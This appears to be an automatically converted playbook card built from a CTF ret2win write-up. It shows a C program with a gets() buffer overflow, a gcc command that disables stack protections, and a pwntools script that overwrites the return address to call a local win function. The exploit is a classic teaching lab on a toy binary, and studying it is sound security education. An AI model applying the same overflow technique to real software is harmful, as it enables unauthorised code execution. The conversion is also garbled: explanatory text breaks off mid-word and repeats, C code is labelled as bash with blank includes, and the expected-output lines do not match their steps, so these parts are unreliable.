---
id: challenge-ret2win-2d064b
name: Ret2win (b615f9)
description: Ret2win challenges are a popular category in Capture The Flag (CTF) competitions, particularly in tasks that involve binary exploitation. The goal is to exploit a vulnerability in a given binary to execute a specific, uninvoked function within the binary, often named something like win, flag, etc. This function, when executed, usually prints out a flag or a success message. The challenge typically involves overwriting the return address on the stack to divert execution flow to the desired function. Here's a more detailed explanation with examples:
category: pwn
triggers: [ret2win, buffer_overflow, unknown]
tools: [python, pwntools, gdb, objdump, file]
artifacts: []
requires: [attachment]
auto: false
trusted: false
priority: 30
network: false
validation: imported
source_playbook: shishirsub10-hacktricks-c527ca23dc2b
source_type: challenge
version: 1.0.0
level: advanced
depends_on: [pwn-category-overview]
references: [skill:pwn-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# Ret2win

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `shishirsub10-hacktricks-c527ca23dc2b.json` (`TECH-795D90D205349B06`)
**Source validation:** `imported`

## When to use

- Ret2win
- buffer_overflow
- Unknown

## Steps

### 1. C Example

Consider a simple C program with a vulnerability and a win function that we intend to call: To compile this program without stack protections and with ASLR disabled, you can use the following command: m32: Compile the program as a 32-bit binary (this is optional but common in CTF challenges). fno-stack-protector: Disable protections against stack overflows. z execstack: Allow execution of code on the stack. no-pie: Disable Position Independent Executable to ensure that the address of the win fun

```bash
#include 
#include 

void win() {
    printf("Congratulations! You've called the win function.\n");
}

void vulnerable_function() {
    char buf[64];
    gets(buf); // This function is dangerous because it does not check the size of the input, leading to buffer overflow.
}

int main() {
    vulnerable_function();
    return 0;
}
```

**Expected:** output file vulnerable.

### 2. C Example (command 2)

Consider a simple C program with a vulnerability and a win function that we intend to call: To compile this program without stack protections and with ASLR disabled, you can use the following command: m32: Compile the program as a 32-bit binary (this is optional but common in CTF challenges). fno-stack-protector: Disable protections against stack overflows. z execstack: Allow execution of code on the stack. no-pie: Disable Position Independent Executable to ensure that the address of the win fun

```bash
gcc -m32 -fno-stack-protector -z execstack -no-pie -o vulnerable vulnerable.c
```

**Expected:** output file vulnerable.

### 3. Python Exploit using Pwntools

For the exploit, we'll use pwntools, a powerful CTF framework for writing exploits. The exploit script will create a payload to overflow the buffer and overwrite the return address with the address of the win function. To find the address of the win function, you can use gdb, objdump, or any other tool that allows you to inspect binary files. For instance, with objdump, you could use: This command will show you the assembly of the win function, including its starting address.&#x20; The Python sc

```python
from pwn import *

# Set up the process and context for the binary
binary_path = './vulnerable'
p = process(binary_path)
context.binary = binary_path

# Find the address of the win function
win_addr = p32(0x08048456)  # Replace 0x08048456 with the actual address of the win function in your binary

# Create the payload
# The buffer size is 64 bytes, and the saved EBP is 4 bytes. Hence, we need 68 bytes before we overwrite the return address.
payload = b'A' * 68 + win_addr

# Send the payload
p.sendline(payload)
p.interactive()
```

**Expected:** return address with the address of the win function.

### 4. Python Exploit using Pwntools (command 2)

For the exploit, we'll use pwntools, a powerful CTF framework for writing exploits. The exploit script will create a payload to overflow the buffer and overwrite the return address with the address of the win function. To find the address of the win function, you can use gdb, objdump, or any other tool that allows you to inspect binary files. For instance, with objdump, you could use: This command will show you the assembly of the win function, including its starting address.&#x20; The Python sc

```bash
objdump -d vulnerable | grep win
```

**Expected:** return address with the address of the win function.

## Placeholders to review

`EBP`

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
